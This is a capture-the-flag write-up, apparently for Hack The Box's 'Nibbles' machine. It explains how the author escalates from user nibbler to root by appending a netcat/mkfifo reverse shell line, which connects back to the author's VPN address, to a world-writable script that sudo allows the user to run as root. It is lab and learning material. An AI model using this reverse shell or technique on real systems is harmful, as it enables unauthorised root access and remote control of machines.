# Nibbles - Privilege Escalation

## Overview

After obtaining a shell as `nibbler`, the next step was to investigate the system and look for a way to gain root privileges.

I started by checking the user's permissions, then explored the files in the home directory for anything that could be useful.

## 1. Checking Sudo Permissions

The first thing I checked was whether the current user had any sudo privileges.

```bash
sudo -l
```

The output showed:

```text
User nibbler may run the following commands on Nibbles:
    (root) NOPASSWD: /home/nibbler/personal/stuff/monitor.sh
```

This was interesting because it meant `nibbler` could execute `monitor.sh` as root without needing a password.

## 2. Investigating the Script

I had already found `personal.zip` in `/home/nibbler`, so I extracted it.

```bash
unzip personal.zip
```

Then checked the contents:

```bash
ls -l personal/stuff/
```

The directory contained `monitor.sh`.

I checked its permissions:

```bash
ls -l personal/stuff/monitor.sh
```

Output:

```text
-rwxrwxrwx 1 nibbler nibbler 4015 May 8 2015 monitor.sh
```

The important part was `rwxrwxrwx`.

The script was writable by everyone, including the current user. Since sudo allowed it to run as root, this created a privilege escalation opportunity.

## 3. Backing Up the Script

Before modifying it, I created a backup.

```bash
cp personal/stuff/monitor.sh personal/stuff/monitor.sh.bak
```

This gave me a copy of the original script in case I needed to restore it.

## 4. Setting Up a Second Listener

I already had my original reverse shell on port 4444, so I opened another terminal and started a new listener:

```bash
nc -nlv 8443
```

My HTB VPN IP address was:

```text
10.10.15.234
```

I used the VPN address because the target needed to connect back through the HTB network.

## 5. Modifying the Script

I appended a reverse shell command to `monitor.sh`:

```bash
echo 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.10.15.234 8443 >/tmp/f' | tee -a /home/nibbler/personal/stuff/monitor.sh
```

The command creates a named pipe and uses Netcat to establish a reverse shell back to my machine.

## 6. Executing the Script as Root

Since `sudo -l` had confirmed that the script could be executed as root without a password, I ran:

```bash
sudo /home/nibbler/personal/stuff/monitor.sh
```

The modified script executed with root privileges and initiated the reverse connection to my second listener.

## 7. Confirming Root Access

Back in the terminal listening on port 8443, I checked my privileges:

```bash
id
```

The expected result was:

```text
uid=0(root) gid=0(root) groups=0(root)
```

This confirmed root-level access.

## What Made This Possible?

Two conditions made the escalation possible:

1. `nibbler` was allowed to execute `monitor.sh` as root without a password.
2. The script was writable by `nibbler`.

The sudo permission alone was not the entire issue. Being able to modify a script that would later execute with root privileges made it possible to execute my own command with those privileges.

## Key Takeaways

- Always check `sudo -l` after obtaining Linux access.
- Pay attention to scripts and binaries that can be executed with elevated privileges.
- Check file permissions, not just ownership.
- A writable script executed through sudo can create a direct privilege escalation path.
- Use a separate listener when establishing another reverse shell, so the original session remains available.
- Confirm privilege escalation with `id` rather than assuming it worked.

